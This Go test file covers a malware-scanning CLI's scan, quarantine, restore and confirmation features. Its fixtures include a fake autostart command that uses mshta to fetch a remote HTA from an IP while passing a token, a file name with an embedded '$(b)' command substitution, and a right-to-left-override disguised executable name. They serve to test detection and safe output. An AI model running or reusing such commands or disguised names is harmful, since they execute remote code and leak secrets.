package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
	"github.com/ultradevx/oopsdex/internal/redact"
)

// guardRunner runs guard on a computer that a test made up.
func guardRunner(c *Computer) func(args ...string) (int, string, string) {
	return func(args ...string) (int, string, string) {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: c, Stdin: strings.NewReader("y\n"), Stdout: &out, Stderr: &errOut}
		code := app.Run(append([]string{"guard"}, args...))
		return code, out.String(), errOut.String()
	}
}

// homeOfTest is the home of somebody on this system. Oopsdex doesn't move a file with a path of another system.
func homeOfTest() string {
	if runtime.GOOS == "windows" {
		return `C:\Users\sara`
	}
	return "/home/sara"
}

func hasAll(t *testing.T, what string, code, wantCode int, out string, wants ...string) {
	t.Helper()
	if code != wantCode {
		t.Errorf("%s: exit code %d, want %d:\n%s", what, code, wantCode, out)
	}
	for _, want := range wants {
		if !strings.Contains(out, want) {
			t.Errorf("%s: %q is missing in:\n%s", what, want, out)
		}
	}
}

func TestGuardScanPlaces(t *testing.T) {
	start := guard.Start{Name: "x.exe", Command: `C:\Tools\x.exe a.js`, Script: "a.js", From: `HKLM\Options\app.exe`, Way: guard.WayInstead, Of: "app.exe", When: "Windows starts it each time somebody opens app.exe."}
	found := guard.Found{Parts: []guard.PartID{guard.PartStarts}, Starts: []guard.Start{start}, Reasons: []guard.Finding{{Start: &start, Why: "Strange."}}}
	var out bytes.Buffer
	printFound(&out, redact.New(nil), []guard.Found{found})
	for _, want := range []string{"● x.exe starts in place of app.exe\n", "  Runs a.js\n  Entry in HKLM\\Options\\app.exe\n  Windows starts it each time somebody opens app.exe.\n"} {
		if !strings.Contains(out.String(), want) {
			t.Errorf("%q is missing in:\n%s", want, out.String())
		}
	}
}

func TestGuardScan(t *testing.T) {
	data, home := t.TempDir(), homeOfTest()
	downloads := filepath.Join(home, "Downloads")
	var report guard.Report
	var problem error
	asked := "nothing"
	computer := &Computer{Data: data, Known: filepath.Join(data, "guard.json"), Home: home, Scan: func(_ context.Context, place string, o guard.ScanOptions) (guard.Report, error) {
		if len(o.Families) == 0 || len(o.Signs) == 0 || o.Known == nil || o.Home != home || o.Progress != nil {
			t.Errorf("wrong options: %+v", o)
		}
		asked = place
		return report, problem
	}}
	run := guardRunner(computer)

	token := "ghp_" + strings.Repeat("a1B2", 9)
	clam := guard.Scan{By: "ClamAV", Looked: true}
	malware := guard.Program{File: filepath.Join(downloads, "invoice\u202efdp.exe"), Name: "invoice\u202efdp.exe", SHA256: "ab", Scan: guard.Scan{By: "ClamAV", Looked: true, Found: true,
		Threats: []guard.Threat{{Name: "Win.Infostealer.Lumma-1", Family: &handbook.Family{ID: "malware/stealer/lumma-stealer", Title: "Lumma Stealer", About: "Steals passwords."}}}}}
	tool := guard.Program{File: filepath.Join(downloads, "tool.exe"), Name: "tool.exe", Scan: clam, Warnings: []guard.Warning{{ID: "unsigned-download", Title: "Nobody signed this download", Why: "x"}}}
	start := guard.Start{Name: "Update", Command: "mshta https://203.0.113.24/a.hta --token=" + token, From: "HKCU"}
	report = guard.Report{Antivirus: "ClamAV", Started: time.Now(), Ended: time.Now(), Known: 1,
		Parts: []guard.Part{
			{ID: guard.PartStarts, Title: "Starts by itself", Total: 14, Done: 14, Ready: true, Look: 1, Unread: []string{"HKLM"}},
			{ID: guard.PartDownloads, Title: "Downloads", Total: 366, Done: 366, Ready: true, Malware: 1, Look: 1, Missed: []guard.Missed{
				{Reason: guard.ReasonCloud, Text: "This is only in the cloud.", Count: 5, Files: []string{"/a", "/b", "/c\n", "/d", "/e"}},
				{Reason: guard.ReasonLink, Text: "This only leads to another place.", Count: 1, Files: []string{"/link"}}}},
		},
		Findings: []guard.Found{
			{Parts: []guard.PartID{guard.PartDownloads}, Program: &malware},
			{Parts: []guard.PartID{guard.PartStarts}, Starts: []guard.Start{start}, Reasons: []guard.Finding{{Start: &start, Why: "Strange.", Do: "Look."}}},
			{Parts: []guard.PartID{guard.PartDownloads}, Program: &tool, Weak: true},
		},
		Extensions: []guard.Extension{{ID: "free.theme", Version: "0.0.1", Editor: "VS Code"}}}

	code, out, errOut := run("--scan")
	hasAll(t, "a quick scan", code, exitProblem, out, "  Starts by itself  14 programs, 1 to look at\n", "  Downloads         366 files, 1 with malware, 1 to look at, 5 not scanned\n",
		"ClamAV warns about 1 file.", "● Lumma Stealer is in your downloads\n  "+filepath.Join(downloads, "invoice?fdp.exe")+"\n\n  Why:   Win.Infostealer.Lumma-1, which is Lumma Stealer: Steals passwords.",
		"1. Don't open it. Move it into the quarantine", "The name of this file has hidden signs", `oopsdex guard --quarantine "the new path"`,
		"If you opened invoice?fdp.exe already, this shows what to do now, step by step:\n         oopsdex guard --opened stealer\n", "● Update starts by itself from an unusual place", "Started by HKCU", "Strange.",
		"Nobody signed 1 program from the internet", "free.theme 0.0.1 (VS Code)", "Nobody knows whether there is malware here:\n  Starts by itself: these need an administrator.\n    HKLM\n  Downloads, 5 files: This is only in the cloud.\n    /a\n    /b\n    /c?\n    and 2 more\n",
		"Oopsdex also left these out:\n  Downloads, 1 file: This only leads", "It left out 1 finding that you know.", "Oopsdex didn't start or change any of these files, and sent nothing. It wrote the result into its history on this computer.")
	hasAll(t, "while it waits", code, exitProblem, errOut, "This can take some minutes. Ctrl+C stops it.")
	for _, wrong := range []string{"What to do after", "--protection"} { // nobody knows that somebody opened it, and there is an antivirus program
		if strings.Contains(out, wrong) {
			t.Errorf("%q shouldn't be in:\n%s", wrong, out)
		}
	}
	if asked != "" || strings.Contains(out, "a1B2a1B2") || strings.Contains(out, "\u202e") {
		t.Errorf("asked about %q, with a secret or an invisible sign:\n%s", asked, out)
	}

	code, out, errOut = run("--json", "--scan=/a folder")
	var got jsonScan
	if err := json.Unmarshal([]byte(out), &got); err != nil || code != exitProblem || errOut != "" || asked != "/a folder" || got.Result != "malware" || got.Total != 380 || got.NotScanned != 5 ||
		len(got.Findings) != 3 || got.Findings[0].Program.Antivirus.Threats[0].Family.Title != "Lumma Stealer" || got.Findings[1].Program != nil || len(got.Findings[1].Reasons) != 1 || !got.Findings[2].Weak ||
		len(got.Opened) != 1 || got.Findings[0].Opened != got.Opened[0].ID || got.Findings[0].Ran || got.Findings[0].Program.Opened != nil || !got.Findings[1].Ran || got.Findings[1].Opened != "" || got.GetAntivirus != nil ||
		!got.Parts[1].LeftOut[0].Open || got.Parts[1].LeftOut[1].Open || strings.Contains(out, "a1B2a1B2") {
		t.Errorf("--json: %d %v %q\n%s", code, err, errOut, out)
	}

	report = guard.Report{Place: "/x", Ended: time.Now(), Antivirus: "ClamAV", Parts: []guard.Part{{ID: guard.PartChosen, Total: 1200, Done: 1200, Scanned: 1200, Ready: true}}}
	code, out, _ = run("--scan", "/x")
	hasAll(t, "nothing found", code, exitOK, out, "/x: 1,200 files, nothing found", "This doesn't prove that everything is fine")
	report.Stopped = true
	code, out, _ = run("/x", "--scan")
	hasAll(t, "stopped", code, exitProblem, out, "The scan was stopped before the end.")
	report = guard.Report{Ended: time.Now(), Parts: []guard.Part{{ID: guard.PartChosen, Total: 3, Done: 3, Ready: true, Missed: []guard.Missed{{Reason: guard.ReasonAntivirus, Text: "ClamAV isn't installed.", Count: 3, Files: []string{"/x/a"}}}}}}
	code, out, _ = run("--scan", "/x")
	hasAll(t, "nobody looked", code, exitProblem, out, "3 files, 3 not scanned", "No antivirus program looked at 3 files", "ClamAV isn't installed.\n    /x/a\n    and 2 more")
	for _, word := range []string{"is safe", "clean"} {
		if strings.Contains(out, word) {
			t.Errorf("nobody can promise this: %s", out)
		}
	}
	report.NoAntivirus = true
	report.Parts = append(report.Parts, report.Parts[0])
	code, out, _ = run("--scan", "/x")
	hasAll(t, "no antivirus program", code, exitProblem, out, "No antivirus program looked at 6 files", "  Do:    ClamAV isn't installed.\n", "         oopsdex guard --protection antivirus\n")
	if strings.Contains(out, "/x/a") || strings.Count(out, "ClamAV isn't installed.") != 1 {
		t.Errorf("it says the same thing for every part:\n%s", out)
	}
	_, out, _ = run("--scan", "/x", "--json")
	if got = (jsonScan{}); json.Unmarshal([]byte(out), &got) != nil || got.Opened == nil || (got.GetAntivirus == nil) != (guard.AntivirusGuide([]handbook.Guide{{ID: "guides/linux/antivirus"}, {ID: "guides/windows/antivirus"}, {ID: "guides/macos/antivirus"}}) == nil) {
		t.Errorf("--json without an antivirus program:\n%s", out)
	}
	if list, err := guard.OpenHistory(data).List(); err != nil || len(list) != 7 || list[6].Result != guard.Malware || list[6].Findings != 3 {
		t.Errorf("the history: %v %+v", err, list)
	}

	// Malware that runs: nobody has to ask whether somebody opened it.
	running := guard.Program{File: filepath.Join(home, "a $(b)"), Name: "a $(b)", SHA256: "ab", Scan: guard.Scan{By: "ClamAV", Looked: true, Found: true, Threats: []guard.Threat{{Name: "Win.Coinminer.Generic-7151250-0"}}}}
	report = guard.Report{Antivirus: "ClamAV", Parts: []guard.Part{{ID: guard.PartRunning, Total: 2, Done: 2, Ready: true, Malware: 1}},
		Findings: []guard.Found{{Parts: []guard.PartID{guard.PartRunning}, Program: &running}, {Parts: []guard.PartID{guard.PartDownloads}, Program: &malware}}}
	code, out, _ = run("--scan")
	hasAll(t, "it runs", code, exitProblem, out, "Somebody opened a $(b) already: it runs, or it starts by itself.\n\n         1. Take this computer offline now", "What to do after a miner ran", "oopsdex guard --opened stealer\n")
	if !strings.Contains(out, "oopsdex guard --quarantine '"+running.File+"'\n") {
		t.Errorf("a terminal would read the name as a command:\n%s", out)
	}
	guide, move := strings.Index(out, "What to do after a miner ran"), strings.Index(out, "oopsdex guard --quarantine")
	if first := strings.Index(out, "1. Take this computer offline now"); first < 0 || guide < first || move < guide || strings.Contains(out[:guide], "Did you open it already?") {
		t.Errorf("first offline, then the steps, and then the file:\n%s", out)
	}
	if strings.Contains(out, "--opened miner") {
		t.Errorf("the steps are there already, so no command for them is needed:\n%s", out)
	}

	// These aren't malware, so nobody has to change passwords.
	adware := guard.Program{File: filepath.Join(home, "ads.exe"), Name: "ads.exe", SHA256: "ab", Scan: guard.Scan{By: "ClamAV", Looked: true, Found: true, Threats: []guard.Threat{{Name: "Win.Adware.Zzunknown-1"}}}}
	report = guard.Report{Antivirus: "ClamAV", Parts: []guard.Part{{ID: guard.PartDownloads, Total: 1, Done: 1, Scanned: 1, Ready: true, Mild: 1}}, Findings: []guard.Found{{Parts: []guard.PartID{guard.PartDownloads}, Program: &adware}}}
	code, out, _ = run("--scan")
	hasAll(t, "adware", code, exitProblem, out, "● An unwanted program is in your downloads", "That isn't malware", "oopsdex guard --quarantine")
	if strings.Contains(out, "--opened") {
		t.Errorf("this only scares people:\n%s", out)
	}
	report = guard.Report{Place: "/empty", Parts: []guard.Part{{ID: guard.PartChosen, Ready: true}}}
	code, out, _ = run("--scan", "/empty")
	hasAll(t, "an empty folder", code, exitProblem, out, "There was nothing to look at.")
	code, out, _ = run("--scan", "/empty", "--json")
	hasAll(t, "an empty folder", code, exitProblem, out, `"result": "nothing to scan"`)

	problem = fs.ErrNotExist
	code, _, errOut = run("--scan", "nope")
	hasAll(t, "a missing folder", code, exitFailure, errOut, "there is no file or folder nope")
	for _, wrong := range [][]string{{"--scan="}, {"--scan", "a", "b"}, {"--scan", "--yes"}, {"--scan", "--watch"}, {"--scan", "--quarantine"}, {"--scan", "--file", "a"}, {"--scan", "--trust=x"}} {
		if code, _, errOut := run(wrong...); code != exitFailure || !strings.Contains(errOut, "--scan") {
			t.Errorf("%q: exit code %d, %q", wrong, code, errOut)
		}
	}
}

func TestProgressLine(t *testing.T) {
	var out bytes.Buffer
	line := progressLine{w: &out, columns: func() int { return 40 }}
	parts := []guard.Part{{ID: guard.PartDownloads, Title: "Downloads", Total: 366, Done: 212}}
	for want, p := range map[string]guard.Progress{
		"\rDownloads: 212 of 366 files  a?.exe\x1b[K":     {Parts: parts, File: "/x/a\n.exe"},
		"\rDownloads: 212 of 366 files  Waiting f…\x1b[K": {Parts: parts, Waiting: "Microsoft Defender"},
		"\rDesktop\x1b[K": {Parts: []guard.Part{{ID: guard.PartDesktop, Title: "Desktop"}}},
	} {
		out.Reset()
		if line.show(p); out.String() != want {
			t.Errorf("%q, want %q", out.String(), want)
		}
	}
}

func TestGuardQuarantine(t *testing.T) {
	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	file := filepath.Join(root, "setup.exe")
	if err := os.WriteFile(file, []byte("MZ"), 0o600); err != nil {
		t.Fatal(err)
	}
	examine := func(ctx context.Context, name string, families []handbook.Family, signs ...handbook.Sign) (guard.Program, error) {
		p, err := guard.Examine(ctx, name, nil)
		p.Scan = guard.Scan{By: "ClamAV", Looked: true, Found: true, Threats: []guard.Threat{{Name: "Win.Infostealer.Lumma-1"}}}
		return p, err
	}
	computer := &Computer{Data: filepath.Join(root, "data"), Examine: examine}
	run := guardRunner(computer)

	code, out, _ := run("--quarantine")
	hasAll(t, "empty", code, exitOK, out, "The quarantine is empty.")
	code, _, errOut := run("--quarantine", file)
	hasAll(t, "it can't ask", code, exitFailure, errOut, "add --yes")
	if _, err := os.Stat(file); err != nil {
		t.Fatal("it moved the file without a yes")
	}
	code, out, _ = run("--quarantine", file, "--yes")
	hasAll(t, "move", code, exitOK, out, "setup.exe is in the quarantine now", "Did you open it already?", "oopsdex guard --opened stealer\n", "oopsdex guard --restore ")
	if _, err := os.Stat(file); err == nil {
		t.Error("the file is still there")
	}
	_, id, _ := strings.Cut(out, "--restore ")
	id = strings.TrimSpace(id)
	code, out, _ = run("--quarantine")
	hasAll(t, "list", code, exitOK, out, "1 file is in the quarantine.", "● setup.exe, 2 bytes\n  ID           "+id+"\n  Moved        ", "  It was here  "+file+"\n", "  Why          ClamAV calls it Win.Infostealer.Lumma-1.")
	code, out, _ = run("--quarantine", "--json")
	var list jsonQuarantine
	if err := json.Unmarshal([]byte(out), &list); err != nil || code != exitOK || len(list.Files) != 1 || list.Files[0].ID != id || list.Files[0].File != file || list.Files[0].Result != "malware" {
		t.Errorf("--json: %v\n%s", err, out)
	}

	code, _, errOut = run("--restore", id)
	hasAll(t, "malware without a yes", code, exitFailure, errOut, "ClamAV calls it Win.Infostealer.Lumma-1.", "add --yes")
	code, out, _ = run("--restore", id, "--yes")
	hasAll(t, "restore", code, exitOK, out, "setup.exe is back at its place:\n  "+file)
	if data, err := os.ReadFile(file); err != nil || string(data) != "MZ" {
		t.Errorf("%v %q", err, data)
	}
	code, _, errOut = run("--restore="+id, "--yes")
	hasAll(t, "twice", code, exitFailure, errOut, "there is no file with the ID "+id)
	if list, err := guard.OpenHistory(computer.Data).List(); err != nil || len(list) != 2 || list[0].What != guard.WhatRestored || list[1].What != guard.WhatMoved || list[1].File != file {
		t.Errorf("the history: %v %+v", err, list)
	}

	code, _, errOut = run("--quarantine", filepath.Join(root, "nope"), "--yes")
	hasAll(t, "a missing file", code, exitFailure, errOut, "there is no file")
	for _, wrong := range [][]string{{"--restore"}, {"--restore="}, {"--quarantine", "--yes"}, {"--quarantine", "a", "b"}, {"--quarantine", "--exclude", "x"}, {"--restore", "a", "--quarantine"}, {"--yes"}} {
		if code, _, errOut := run(wrong...); code != exitFailure || errOut == "" {
			t.Errorf("%q: exit code %d, %q", wrong, code, errOut)
		}
	}
}

func TestAskYes(t *testing.T) {
	for answer, want := range map[string]bool{"y\n": true, "YES \n": true, "n\n": false, "\n": false, "": false, "yeah\n": false, "y": true} {
		if got := askYes(context.Background(), strings.NewReader(answer), &bytes.Buffer{}, "Really?"); got != want {
			t.Errorf("%q: %v", answer, got)
		}
	}
	ctx, stop := context.WithCancel(context.Background())
	stop()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	defer w.Close()
	if askYes(ctx, r, &bytes.Buffer{}, "Really?") {
		t.Error("Ctrl+C is no yes")
	}
}
